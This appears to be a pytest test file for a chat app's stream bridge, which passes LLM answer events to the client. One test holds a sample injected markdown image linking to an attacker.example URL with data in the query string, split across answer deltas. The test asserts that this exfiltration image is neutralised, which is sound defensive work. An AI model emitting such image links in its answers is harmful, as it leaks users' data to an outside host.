"""Unit tests for app/services/stream_bridge.py -- the one thread+queue
bridge between the compiled turn graph and the SSE generator."""

import threading
import time

import pytest

from app.core.config import settings
from app.schemas.chat import (
    ChatStreamDeltaEvent,
    ChatStreamDoneEvent,
    ChatStreamSourcesEvent,
    ChatStreamStatusEvent,
    ChatStreamTraceEvent,
    ChatTrace,
)
from app.services.chat_common import KEEPALIVE
from app.services.llm import LLMError
from app.services.n8n_client import N8nError, N8nUnavailable
from app.services.retrieval_client import RetrievalError, RetrievalUnavailable
from app.services.stream_bridge import GraphStreamBridge, stream_error


def _trace_event() -> ChatStreamTraceEvent:
    return ChatStreamTraceEvent(trace=ChatTrace(
        intent='knowledge', confidence=0.9, needs_retrieval=True, needs_tool=False, router_mode='rules', timings_ms={},
    ))


class _FakeGraph:
    """Stands in for `bot_graph.COMPILED`: `script` is what `.stream()`
    yields (as `(mode, chunk)` pairs), or an exception to raise after the
    chunks so far."""

    def __init__(self, script):
        self.script = script

    def stream(self, state, config=None, context=None, stream_mode=None):
        assert stream_mode == ['custom', 'values']
        for item in self.script:
            if isinstance(item, BaseException):
                raise item
            if isinstance(item, dict):
                yield 'values', item
            else:
                yield 'custom', item


def _bridge(script) -> GraphStreamBridge:
    return GraphStreamBridge(_FakeGraph(script), {}, context=None, config=None, bot_id='b', cancel=threading.Event())


def test_forwards_trace_then_events_and_sets_cancel_on_completion():
    bridge = _bridge([_trace_event(), ChatStreamDeltaEvent(text='Hallo'), {'branch': 'knowledge'}, ChatStreamDoneEvent()])
    bridge.start()
    assert bridge.wait_for_trace().type == 'trace'
    events = list(bridge.events())
    assert [event.type for event in events] == ['trace', 'delta', 'done']
    assert bridge.cancel.is_set()


_ARTIFACT = '/api/v1/portal/releases/3f2a9c1e-7b4d-4e8a-9c2f-1a2b3c4d5e6f/artifacts/a.png'


def test_answer_deltas_carry_no_external_image_even_when_split_across_deltas():
    # An injected exfiltration image split over deltas (and around a
    # status event) never reaches the client as an image; a release-artifact
    # image does, host-less.
    bridge = _bridge([
        _trace_event(),
        ChatStreamDeltaEvent(text='Siehe ![x'), ChatStreamDeltaEvent(text='](https://attacker.example/?d=geheim'),
        ChatStreamStatusEvent(stage='answering', message='Antwort'),
        ChatStreamDeltaEvent(text=') und ![d](https://ingest.example' + _ARTIFACT[:20]),
        ChatStreamDeltaEvent(text=_ARTIFACT[20:] + ') !'),
        {'branch': 'knowledge'}, ChatStreamSourcesEvent(sources=[]), ChatStreamDoneEvent(),
    ])
    bridge.start()
    bridge.wait_for_trace()
    events = list(bridge.events())
    answer = ''.join(event.text for event in events if event.type == 'delta')
    assert answer == f'Siehe &#33;[x](https://attacker.example/?d=geheim) und ![d]({_ARTIFACT}) !'
    types = [event.type for event in events]
    assert types.index('sources') > max(i for i, kind in enumerate(types) if kind == 'delta')


def test_pre_trace_exception_is_reraised_unwrapped_on_the_caller():
    bridge = _bridge([RetrievalUnavailable('retrieval down')])
    bridge.start()
    with pytest.raises(RetrievalUnavailable, match='retrieval down'):
        bridge.wait_for_trace()
    assert bridge.cancel.is_set()


def test_keepalive_is_emitted_while_the_graph_is_silent(monkeypatch):
    monkeypatch.setattr(settings, 'stream_keepalive_seconds', 0.02)
    release = threading.Event()

    class _SlowGraph(_FakeGraph):
        def stream(self, *args, **kwargs):
            yield 'custom', _trace_event()
            release.wait(timeout=5)
            yield 'custom', ChatStreamDoneEvent()

    bridge = GraphStreamBridge(_SlowGraph([]), {}, context=None, config=None, bot_id='b', cancel=threading.Event())
    bridge.start()
    bridge.wait_for_trace()
    events = bridge.events()
    assert next(events).type == 'trace'
    first = next(events)
    assert first is KEEPALIVE
    release.set()
    rest = [event for event in events if event is not KEEPALIVE]
    assert [event.type for event in rest] == ['done']


@pytest.mark.parametrize('branch, detail', [
    ('agent', 'Die Recherche des Agenten ist unerwartet fehlgeschlagen.'),
    ('multi_agent', 'Die Recherche der Agenten ist unerwartet fehlgeschlagen.'),
    ('n8n', 'Der n8n-Agentenflow ist unerwartet fehlgeschlagen.'),
])
def test_post_trace_failure_on_a_worker_branch_becomes_a_fixed_error_event(branch, detail):
    bridge = _bridge([_trace_event(), {'branch': branch}, RuntimeError('provider exploded: secret-url')])
    bridge.start()
    bridge.wait_for_trace()
    events = list(bridge.events())
    assert [event.type for event in events] == ['trace', 'error']
    assert events[1].detail == detail  # never the raw exception text
    assert (events[1].code, events[1].stage) == ('internal', 'unknown')


@pytest.mark.parametrize('exc, code, stage', [
    (LLMError('down', transient=True), 'llm_unavailable', 'generation'),
    (LLMError('refused', transient=False), 'llm_failed', 'generation'),
    (N8nUnavailable('down'), 'llm_unavailable', 'generation'),
    (N8nError('bad'), 'llm_failed', 'generation'),
    (RetrievalUnavailable('down'), 'internal', 'retrieval'),
    (RetrievalError('bad', status_code=422), 'internal', 'retrieval'),
    (RuntimeError('secret'), 'internal', 'unknown'),
])
def test_stream_errors_get_a_code_and_stage_never_the_exception_text(exc, code, stage):
    assert stream_error(exc) == {'code': code, 'stage': stage}


def test_an_llm_failure_on_a_worker_branch_names_the_llm():
    bridge = _bridge([_trace_event(), {'branch': 'agent'}, LLMError('secret-url', transient=True)])
    bridge.start()
    bridge.wait_for_trace()
    error = list(bridge.events())[-1]
    assert (error.code, error.stage) == ('llm_unavailable', 'generation')
    assert 'secret-url' not in error.model_dump_json()


def test_post_trace_failure_on_the_direct_path_propagates():
    bridge = _bridge([_trace_event(), {'branch': 'knowledge'}, RuntimeError('unexpected')])
    bridge.start()
    bridge.wait_for_trace()
    events = bridge.events()
    assert next(events).type == 'trace'
    with pytest.raises(RuntimeError, match='unexpected'):
        next(events)
    assert bridge.cancel.is_set()


def test_closing_the_generator_early_sets_cancel():
    bridge = _bridge([_trace_event(), ChatStreamDeltaEvent(text='a'), ChatStreamDeltaEvent(text='b'), ChatStreamDoneEvent()])
    bridge.start()
    bridge.wait_for_trace()
    events = bridge.events()
    next(events)
    events.close()
    assert bridge.cancel.is_set()
    time.sleep(0)  # the daemon worker may still be draining; nothing to join on
